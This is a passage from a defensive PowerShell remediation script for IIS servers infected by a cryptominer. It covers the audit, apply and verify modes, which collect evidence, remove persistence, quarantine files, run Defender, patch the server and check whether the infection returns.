    Write-Host '=== Step 2/2: full scan, cleanup and patching (/apply) ==='
    $Mode = 'apply'
}

$isAdmin = Test-Admin
if ($Mode -eq 'apply' -and -not $isAdmin) { Write-Host 'ERROR: /apply requires an elevated (Administrator) prompt. Nothing was changed.'; [Environment]::Exit(5) }
if (-not $isAdmin) { Add-Coverage 'Privileges' 'Partial' 'not running as Administrator: process, exclusion, log and file visibility is limited' }
if ($Mode -eq 'enableiis') { if (-not $isAdmin) { Write-Host 'Requires Administrator.'; [Environment]::Exit(5) }; Write-Host 'Re-enabling IIS (only do this after the .NET fix is installed and the server has been rebooted).'; Enable-Iis; [Environment]::Exit(0) }
if ((Test-Path -LiteralPath $IRRoot) -and ((Get-Item -LiteralPath $IRRoot -Force).Attributes -band [IO.FileAttributes]::ReparsePoint)) { Write-Host "ERROR: $IRRoot is a link/junction. Refusing to use it. Nothing was changed."; [Environment]::Exit(7) }
if ($isAdmin) {
    New-RestrictedDir $IRRoot
    & icacls.exe $IRRoot /setowner '*S-1-5-32-544' /T /C /Q 2>$null | Out-Null
    if (Test-Path -LiteralPath $StateFile) { & icacls.exe $StateFile /reset /Q 2>$null | Out-Null }
} elseif (-not (Test-Path $IRRoot)) { New-Item -ItemType Directory -Path $IRRoot -Force | Out-Null }
if (-not (Test-Path $RepDir)) { New-Item -ItemType Directory -Path $RepDir -Force | Out-Null }
try { Start-Transcript -Path (Join-Path $RepDir ("{0}_{1}_{2}_console.log" -f $env:COMPUTERNAME,$Mode,$RunId)) -Force | Out-Null } catch {}

Write-Host "Webdade-Miner-Remediation $ScriptVersion - mode $Mode - collecting (this can take several minutes on large disks)..."
if ($Mode -eq 'apply') {
    $qpRun = Join-Path $IRRoot $RunId; New-RestrictedDir $qpRun; $qpQ = Join-Path $qpRun 'quarantine'; New-Item -ItemType Directory -Path $qpQ -Force | Out-Null
    try { Invoke-QuickPass $qpRun $qpQ } catch { Write-Host "quick pass error: $($_.Exception.Message)"; [void]$script:Failures.Add("quick pass: $($_.Exception.Message)") }
}
$sys = Invoke-SystemDetection
$extra = [ordered]@{ Reboot=(Test-RebootPending); Notes=@() }
if ($script:QuickMeta.Count) { $extra.Notes += "Quick pass quarantined $($script:QuickMeta.Count) known incident file(s) that were in use by running processes: " + (@($script:QuickMeta | ForEach-Object { $_.OriginalPath }) -join '; ') }

if ($Mode -eq 'audit') {
    try { $extra.Patch = Invoke-Patching $false } catch { $extra.Notes += "patch status check failed: $($_.Exception.Message)" }
    $hv = Get-HostVerdict $sys.Ctx
    [void](Write-Report 'audit' $sys $hv $extra); [Environment]::Exit((Get-ExitCode $hv $extra))
}

if ($Mode -eq 'apply') {
    $runDir = Join-Path $IRRoot $RunId; New-RestrictedDir $runDir
    $qDir = Join-Path $runDir 'quarantine'; New-Item -ItemType Directory -Path $qDir -Force | Out-Null
    $hvBefore = Get-HostVerdict $sys.Ctx
    $confirmed = @($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' -and -not $_.Protected })
    $confPersist = @($sys.Ctx.Persist | Where-Object { $_.Verdict -eq 'Confirmed' })
    $script:ConfirmedPaths = @($confirmed | ForEach-Object { $_.Path.ToLowerInvariant() })
    $evDir = Export-Evidence $runDir $sys.Ctx $sys.Procs $sys.Conns $sys.Defender
    foreach ($lf in @($sys.Iis.Files)) { try { Copy-Item -LiteralPath $lf -Destination (Join-Path $evDir ('iis_' + (Split-Path (Split-Path $lf -Parent) -Leaf) + '_' + (Split-Path $lf -Leaf))) -ErrorAction Stop } catch { Add-Action 'Copy IIS log' $lf 'FAILED' $_.Exception.Message } }
    foreach ($c in $confirmed) { $c | Select-Object Path,Verdict,Reason,@{n='Facts';e={$_.Facts}},@{n='Evidence';e={@($_.Evidence)}} | ConvertTo-Json -Depth 4 | Add-Content (Join-Path $evDir 'confirmed-items.json') -Encoding UTF8 }
    Write-Host "[$(Get-Date -f HH:mm:ss)] confirmed: $($confirmed.Count) files, $($confPersist.Count) autostarts. Exporting evidence and cleaning..."
    # 0) cut the entry point: stop and disable IIS (W3SVC, WAS) unless /keepiis
    $netFixed = $false; if ($NetKBs.Count) { try { $netFixed = [bool](@(Get-HotFix -ErrorAction Stop | Where-Object { $NetKBs -contains ([string]$_.HotFixID).ToUpper() }).Count) } catch {} }
    $rbNow = @(Test-RebootPending | Where-Object { $_ -in 'CBS','WindowsUpdate','WUA' })
    if ($KeepIis) { $extra.Notes += '/keepiis: IIS was left running - the server stays exposed until the .NET fix is installed and it is rebooted' }
    elseif ($netFixed -and -not $rbNow -and $hvBefore.Confirmed -eq 0 -and $script:QuickMeta.Count -eq 0) { $extra.Notes += 'IIS left unchanged: the .NET fix is installed, no update reboot is pending and no confirmed infection was found' }
    else { Disable-Iis }
    # 1) persistence first, so nothing relaunches the miner
    foreach ($pf in $confPersist) { Remove-ConfirmedPersistence $pf $evDir }
    # 2) watchdog/launcher processes (script hosts running confirmed scripts), then images of confirmed files
    $hostProcs = @(); $imgProcs = @()
    foreach ($c in $confirmed) { foreach ($p in $c.Procs) { if ($p.Link -eq 'cmdline') { $hostProcs += $p } else { $imgProcs += $p } } }
    foreach ($p in ($hostProcs | Sort-Object Pid -Unique)) { Stop-VerifiedProcess $p 'runs a confirmed watchdog/launcher/downloader' }
    foreach ($p in ($imgProcs | Sort-Object Pid -Unique)) { Stop-VerifiedProcess $p 'image is a confirmed malicious file' }
    # services whose process is a confirmed image are handled through persistence removal above
    # 3) quarantine
    $qmeta = @(); foreach ($c in $confirmed) { $m = Move-ToQuarantine $c $qDir; if ($m) { $qmeta += $m } }
    # 3b) suspicious (unconfirmed) files: quarantined too, restorable from the .quarantine + .json pair
    $suspMeta = @()
    if ($KeepSuspicious) { $extra.Notes += '/keepsuspicious: suspicious items were left in place' }
    else {
        $ownRoot = (Join-Path $env:ProgramData 'Webdade').TrimEnd('\') + '\'
        foreach ($c in @($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Suspicious' -and -not $_.Protected })) {
            if ($c.Path.StartsWith($ownRoot,'OrdinalIgnoreCase')) { Add-Action 'Quarantine' $c.Path 'left in place' 'provider tooling folder (ProgramData\Webdade) is never auto-quarantined'; continue }
            if (@($c.Cats.Keys | Where-Object { $_ -notin 'PERSIST','PROCESS' }).Count -eq 0) { Add-Action 'Quarantine' $c.Path 'left in place' 'suspicious only because it autostarts/runs from a non-system location; no miner or incident content - review'; continue }
            foreach ($sp in @($c.Procs | Sort-Object Pid -Unique)) { Stop-VerifiedProcess $sp 'runs a suspicious item that is being quarantined' }
            $c.Reason = "SUSPICIOUS (not confirmed): $($c.Reason)"; $m = Move-ToQuarantine $c $qDir; if ($m) { $suspMeta += $m } }
        if ($suspMeta.Count) { $extra.Notes += "Quarantined $($suspMeta.Count) SUSPICIOUS (unconfirmed) file(s); restore a wrongly taken file from $qDir (original path is in its .json): " + (@($suspMeta | ForEach-Object { $_.OriginalPath }) -join '; ') }
    }
    # 3b2) processes still running from a file that was just quarantined, or whose image deleted itself and sits next to / points at quarantined items
    $qPaths = @(@($qmeta) + @($suspMeta) + @($script:QuickMeta) | ForEach-Object { [string]$_.OriginalPath } | Where-Object { $_ })
    $qDirs = @($qPaths | ForEach-Object { [IO.Path]::GetDirectoryName($_) } | Where-Object { $_ -and -not (Test-SharedDir $_) } | Select-Object -Unique)
    if ($qPaths.Count) {
        foreach ($w in @(Get-CimInstance Win32_Process -ErrorAction SilentlyContinue)) {
            $e = [string]$w.ExecutablePath; if (-not $e -or [int]$w.ProcessId -eq $PID -or (Test-Path -LiteralPath $e)) { continue }
            if ($CriticalProcNames -contains ([string]$w.Name).ToLower()) { continue }
            $cl = [string]$w.CommandLine
            $near = ($qDirs -contains [IO.Path]::GetDirectoryName($e)) -or (@($qPaths | Where-Object { $_ -ieq $e -or $cl.IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 }).Count -gt 0)
            if (-not $near) { continue }
            try { Stop-Process -Id $w.ProcessId -Force -ErrorAction Stop; Add-Action 'Stop process' "PID $($w.ProcessId) $($w.Name)" 'OK' "its image file $e is no longer on disk and it belongs to quarantined items; cmd: $cl" }
            catch { Add-Action 'Stop process' "PID $($w.ProcessId) $($w.Name)" 'FAILED' $_.Exception.Message }
        }
    }
    # 3c) known attacker artefacts, 3d) suspect admin accounts
    Remove-AttackerArtefacts $sys.Ctx $evDir $qDir
    if ($KeepAccounts) { $extra.Notes += '/keepaccounts: local accounts were not changed' } else { Disable-SuspectAdmins $evDir }
    # 4) Defender exclusions tied to the infection
    Remove-TiedExclusions $sys.Defender $confirmed
    # 5) Defender scan
    if ($sys.Defender.Available -and $sys.Defender.Active) {
        try { $t0 = Get-Date; try { Update-MpSignature -ErrorAction Stop; Add-Action 'Defender signature update' '' 'OK' '' } catch { Add-Action 'Defender signature update' '' 'FAILED' $_.Exception.Message }
              Start-MpScan -ScanType QuickScan -ErrorAction Stop
              $new = @(Get-MpThreatDetection -ErrorAction SilentlyContinue | Where-Object { $_.InitialDetectionTime -ge $t0 })
              $extra.Defscan = "QuickScan completed; new detections: $($new.Count) " + (($new | ForEach-Object { ($_.Resources -join ',') }) -join ' | ')
              Add-Action 'Defender quick scan' '' 'OK' $extra.Defscan } catch { $extra.Defscan = "Defender scan failed: $($_.Exception.Message)"; Add-Action 'Defender quick scan' '' 'FAILED' $_.Exception.Message }
    } else { $extra.Defscan = "Defender not available/active ($($sys.Defender.Status)); no AV scan performed"; $extra.Notes += $extra.Defscan }
    Write-Host "[$(Get-Date -f HH:mm:ss)] security updates (can take a long time)..."
    # 6) patching
    if ($NoPatch) { $extra.Notes += '/nopatch: updates were not installed'; try { $extra.Patch = Invoke-Patching $false } catch {} }
    else { try { $extra.Patch = Invoke-Patching $true } catch { $extra.Notes += "patching failed: $($_.Exception.Message)"; [void]$script:Failures.Add("patching: $($_.Exception.Message)") } }
    Write-Host "[$(Get-Date -f HH:mm:ss)] re-scanning to check whether anything came back..."
    # 7) re-scan to see whether anything reappeared
    $savedCov = @($script:Coverage); $script:Coverage.Clear()
    Start-Sleep -Seconds 20
    $lightRoots = @($confirmed | ForEach-Object { [IO.Path]::GetDirectoryName($_.Path) } | Where-Object { $_ -and $_.Length -gt 3 } | Select-Object -Unique)
    $post = Invoke-SystemDetection -SweepOverride $lightRoots
    $postConf = @($post.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' }) + @($post.Ctx.Persist | Where-Object { $_.Verdict -eq 'Confirmed' })
    $script:Coverage.Clear(); foreach ($c in $savedCov) { [void]$script:Coverage.Add($c) }
    $extra.Return = $(if ($postConf.Count) { "YES - $($postConf.Count) confirmed item(s) present after cleanup: " + (@($postConf | ForEach-Object { if ($_.Path) { $_.Path } else { "$($_.Entry.Type) $($_.Entry.Name)" } }) -join '; ') } else { 'no confirmed items found in the post-cleanup rescan (recheck with /verify after reboot)' })
    $extra.CleanupStatus = $(if ($script:Failures.Count -or $postConf.Count) { 'INCOMPLETE - see failures / remaining items' } elseif ($confirmed.Count -or $confPersist.Count -or $script:QuickMeta.Count -or $suspMeta.Count) { "COMPLETED: confirmed items cleaned, $($suspMeta.Count) suspicious file(s) quarantined" } else { 'NOTHING TO CLEAN - no confirmed items' })
    $extra.Reboot = Test-RebootPending
    $extra.Notes += "Evidence and quarantine: $runDir (Administrators/SYSTEM only)"
    $state = [ordered]@{ RunId=$RunId; Host=$env:COMPUTERNAME; TimeUtc=(Get-Date).ToUniversalTime().ToString('s'); Quarantined=@($qmeta) + @($script:QuickMeta)
        ConfirmedPaths=@($confirmed | ForEach-Object { $_.Path }); ConfirmedHashes=@(@($confirmed | ForEach-Object { $_.Facts.Sha256 }) + @($script:QuickMeta | ForEach-Object { $_.Sha256 }) | Where-Object { $_ })
        Persistence=@($confPersist | ForEach-Object { [ordered]@{Type=$_.Entry.Type;Name=$_.Entry.Name;Command=$_.Entry.Command} })
        ProcessNames=@(@($confirmed | ForEach-Object { $_.Procs } | ForEach-Object { $_.Name }) + @($script:QuickNames) | Where-Object { $_ -and ($ScriptHosts -notcontains ([string]$_).ToLower()) } | Select-Object -Unique) }
    $prev=@(); if (Test-Path $StateFile) { try { $prev = @((Get-Content $StateFile -Raw | ConvertFrom-Json) | ForEach-Object { $_ }) } catch {} }
    try { (@($prev) + @([pscustomobject]$state)) | ConvertTo-Json -Depth 6 | Set-Content $StateFile -Encoding UTF8 } catch { [void]$script:Failures.Add("state file: $($_.Exception.Message)") }
    $hv = Get-HostVerdict $sys.Ctx
    if ($script:QuickMeta.Count -and $hv.Verdict -notlike 'CONFIRMED*') { $hv.Verdict = 'CONFIRMED INFECTION'; $hv.Confirmed = $script:QuickMeta.Count }
    $hv | Add-Member -NotePropertyName 'BeforeCleanup' -NotePropertyValue $hvBefore.Verdict -Force
    [void](Write-Report 'apply' $sys $hv $extra); [Environment]::Exit((Get-ExitCode $hv $extra))
}

if ($Mode -eq 'verify') {
    try { $extra.Patch = Invoke-Patching $false } catch { $extra.Notes += "patch status check failed: $($_.Exception.Message)" }
    $ret = @()
    if (Test-Path $StateFile) {
        try { $st = @((Get-Content $StateFile -Raw | ConvertFrom-Json) | ForEach-Object { $_ }) } catch { $st=@(); $extra.Notes += "state file unreadable: $($_.Exception.Message)" }
        foreach ($s in $st) {
            foreach ($q in @($s.Quarantined)) { if ($q.OriginalPath -and (Test-Path -LiteralPath $q.OriginalPath)) { $h = (Get-FileHash -LiteralPath $q.OriginalPath -Algorithm SHA256 -ErrorAction SilentlyContinue).Hash; $ret += "file reappeared at original path $($q.OriginalPath) (sha256 now $h, was $($q.Sha256))" } }
            foreach ($pe in @($s.Persistence)) { $hit = @($sys.Ctx.Persist | Where-Object { $_.Entry.Type -eq $pe.Type -and $_.Entry.Name -eq $pe.Name }); if ($hit) { $ret += "persistence reappeared: $($pe.Type) $($pe.Name) :: $($hit[0].Entry.Command)" } }
            foreach ($pn in @($s.ProcessNames)) { if ($pn -and ($sys.Procs | Where-Object { $_.Name -ieq $pn -and $_.ExecutablePath -and -not (Test-UnderWindows $_.ExecutablePath) })) { $ret += "process with previously confirmed name running again: $pn" } }
            foreach ($h in @($s.ConfirmedHashes)) { $hit = @($sys.Ctx.Cands.Values | Where-Object { $_.Facts.Sha256 -eq $h }); foreach ($x in $hit) { $ret += "previously quarantined content present again: $($x.Path)" } }
        }
        $extra.Notes += "Compared against $(@($st).Count) previous /apply run(s) in $StateFile"
    } else { $extra.Notes += 'No previous /apply state found; /verify performed a full detection only.' }
    $conf = @($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' })
    $extra.Return = $(if ($ret.Count -or $conf.Count) { 'YES - ' + (($ret + @($conf | ForEach-Object { "confirmed: $($_.Path)" })) -join ' ; ') } else { 'not detected within the checks performed' })
    $hv = Get-HostVerdict $sys.Ctx
    if ($ret.Count -and $hv.Verdict -notlike 'CONFIRMED*') { $hv.Verdict = 'CONFIRMED INFECTION (return of previously cleaned items)' }
    [void](Write-Report 'verify' $sys $hv $extra); [Environment]::Exit((Get-ExitCode $hv $extra))
}
